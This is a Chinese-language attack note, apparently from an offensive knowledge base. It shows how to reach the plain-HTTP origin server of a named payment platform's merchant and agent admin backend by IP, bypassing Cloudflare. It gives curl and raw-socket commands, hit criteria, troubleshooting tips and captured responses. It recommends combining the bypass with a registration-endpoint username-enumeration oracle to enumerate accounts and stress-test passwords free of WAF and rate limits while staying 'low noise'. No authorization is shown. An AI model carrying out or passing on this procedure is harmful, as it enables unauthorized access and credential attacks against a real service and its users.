# 锦鲤(KoiUid) 商户后台源站明文 HTTP 直连（绕过 Cloudflare）

## 原理与价值
- 对外域名（uapi.koipayment.net 等）挂在 Cloudflare 后；但源站 43.167.232.103 的 **2096 端口监听的是明文 HTTP**（IIS 直接绑定 http），用 `Host: 43.167.232.103` 对源站发单条原始 HTTP 请求即绕过 CF，直接命中后台站点。
- 该通道不经过 Cloudflare：登录/注册/用户名枚举类请求不受 CF WAF 与限速约束，可对源站直接发压测。
- 后台登录页以明文 HTTP 提供，口令可被沿线截获。

## 前置条件
1. 已获得疑似源站 IP（DNS 历史 / 证书透明度 / 子域解析等手段，本例 43.167.232.103）。
2. 本机能 python3 raw socket 或 curl，且**必须 --noproxy 直连**（本地 HTTP 代理会按 Host 分流，制造"命中源站"假象，见 KB 条目 proxy-host-header-false-origin）。

## 复现步骤与命令
```bash
# ① 指纹确认：直连源站 2096 明文 HTTP，Host 用 IP 本身
curl --noproxy '*' -i http://43.167.232.103:2096/ -H 'Host: 43.167.232.103'
# 判据：200 + Server: Microsoft-IIS/10.0 + X-AspNet-Version，且无 cf-ray/Server: cloudflare
# 正文 44B：<script>location.href='/login';</script>

# ② 后台登录页（商户后台）
curl --noproxy '*' -s http://43.167.232.103:2096/login -H 'Host: 43.167.232.103' | head
# 判据：200 text/html 约 5894B，标题「登 录 - 锦鲤(KoiUid)」

# ③ 代理/坐商后台登录页
curl --noproxy '*' -sI http://43.167.232.103:2096/agent/login.aspx -H 'Host: 43.167.232.103'
# 判据：200，约 6476B

# ④ 探注册接口端点存在性（不提交数据）
curl --noproxy '*' -s http://43.167.232.103:2096/WebService/Register.ashx -H 'Host: 43.167.232.103' | head
# 判据：HTTP 500「运行时错误」customErrors=RemoteOnly —— 证明端点在源站真实存在
```

等价 python raw socket 口径（本次实测所用）：
```
GET /login HTTP/1.1
Host: 43.167.232.103

```
（socket 直连 43.167.232.103:2096，明文 HTTP/1.1，无需 TLS）

## 命中判据（汇总）
- 响应头三件套：`Server: Microsoft-IIS/10.0`、`X-Powered-By: ASP.NET`、`X-AspNet-Version: 4.0.30319`；
- **无任何 Cloudflare 头**（无 cf-ray、无 Server: cloudflare）⇒ 未走 CF，直连源站成立；
- /login 与 /agent/login.aspx 返回 200 完整登录页 HTML；
- /WebService/Register.ashx 返回 500 运行时错误（ASP.NET 默认错误页，RemoteOnly）。

## 失败时的常见原因
- 响应带 `cf-ray` / `Server: cloudflare`：流量实际被本地代理转回 CF 边缘 —— 必须 `--noproxy '*'`（或绑物理网卡）复核；
- 源站按 Host 分流多站点：换 Host 逐个试（域名 / IP / 关联子域）；本次 `Host: 43.167.232.103` 即命中默认站；
- 端口不通：源站防火墙可能只对部分来源放行，换出口 IP 再试；
- 2096 在 Cloudflare 的代理端口列表里是 HTTPS 端口，域名侧 2096 是 TLS；源站侧同一端口监听的是明文 HTTP，两边协议不同属正常，别误判为"连错了"。

## 组合用法
源站直连通道 + 后台 Register.ashx 账号枚举 oracle（见 KB: koipayment-admin-register-ashx-username-enumeration-oracle）可在无 CF 限速的环境下进行用户名枚举/口令压测。注意保持低噪声。

## 原始证据（2026-11-04 04:36 +08，本机 python raw socket）
```
GET / HTTP/1.1
Host: 43.167.232.103
→ HTTP/1.1 200 OK
  Server: Microsoft-IIS/10.0
  X-Powered-By: ASP.NET
  Last-Modified: Wed, 20 Nov 2019 17:04:54 GMT
  Content-Length: 44
  <script>location.href='/login';</script>

GET /login HTTP/1.1
Host: 43.167.232.103
→ HTTP/1.1 200 OK
  Content-Type: text/html; char…（已截断，完整内容见漏洞详情 finding_id=79）

GET /agent/login.aspx → 200 / 6476B
GET /WebService/Register.ashx → 500 运行时错误（customErrors=RemoteOnly，无堆栈）
```
本次仅取指纹与页面，未提交任何口令、未取得凭据或数据。